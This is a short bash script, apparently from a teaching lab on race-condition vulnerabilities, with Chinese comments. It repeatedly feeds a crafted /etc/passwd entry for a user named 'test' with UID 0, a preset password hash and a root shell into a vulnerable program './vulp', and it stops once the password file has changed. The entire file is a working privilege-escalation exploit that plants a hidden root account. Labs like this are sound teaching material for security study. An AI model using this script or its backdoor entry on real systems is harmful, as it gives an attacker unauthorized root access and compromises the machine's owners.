#!/bin/bash
CHECK_FILE="ls -l /etc/passwd"

old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]      # 检查 /etc/passwd 是否被修改
do
    echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp   # 运行漏洞程序
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
